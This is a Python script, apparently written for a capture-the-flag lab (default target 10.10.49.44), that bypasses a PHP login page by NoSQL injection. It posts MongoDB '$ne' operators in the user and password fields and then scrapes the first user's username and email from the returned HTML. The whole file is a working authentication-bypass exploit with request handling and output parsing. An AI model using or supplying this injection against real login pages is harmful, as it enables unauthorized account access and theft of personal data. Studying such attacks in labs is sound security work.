import requests
import re
import sys
from requests.exceptions import (
    ConnectionError, Timeout, HTTPError, RequestException
)
from urllib.parse import unquote_plus

# Used to extract username and email from the HTML response
def extract_from_html(html, label):
    pattern = re.compile(rf"<td>\s*{re.escape(label)}\s*</td>\s*<td>\s*([^<]*)\s*</td>", re.IGNORECASE)
    data = pattern.search(html)
    return data.group(1)


# Get the information about the first user by bypassing the login screen
def bypass_login_screen(url):
    data = [
        ("user[$ne]", "admain"),
        ("pass[$ne]", "abcd"),
        ("remember", "on")
    ]

    session = requests.Session()

    # Prepare request before sending
    req = requests.Request("POST", url, data=data)
    prepped = session.prepare_request(req)

    print("Encoded body:", prepped.body)
    print("Decoded body:", unquote_plus(prepped.body))

    try: 
        response = session.send(prepped, timeout=(5,10))
    except KeyboardInterrupt:
        # print(e)
        print("\nOperation cancelled by user (KeyboardInterrupt). Exiting.")
        sys.exit(1)

    except ConnectionError as ce:
        print("Connection failed:", ce)
        sys.exit(2)

    except Timeout as te:
        print("Request timed out:", te)
        sys.exit(3)

    except RequestException as rexc:
        # catches other requests exceptions
        print("Requests error:", rexc)
        sys.exit(4)

    except Exception as e:
        # fallback for any other unexpected exception
        print("Unexpected error:", e)
        sys.exit(5)

    # If we reach here, response may be set (even for HTTPError we kept it)
    if response is None:
        print("No response object available — request did not run.")
        sys.exit(6)

    if response.history:
        for r in response.history:
            print("Redirected:", r.status_code, r.headers.get("Location"))

    html = response.text
    username = extract_from_html(html=html, label="User:")
    email = extract_from_html(html=html, label="email:")
    full_name = extract_from_html(html=html, label="Full Name:")
    return username, email


# Main program starts from here
if __name__ == '__main__':
    target_ip = input("Enter Target IP: ") or "10.10.49.44"
    url = f"http://{target_ip}/login.php"
    username, email = bypass_login_screen(url)
    print("-" * 40)
    print(f"Username: {username}")
    print(f"Email: {email}")
    print("-" * 40)
    # print(f"Full Name: {extract_from_html(html=html, label="Full Name:")}")
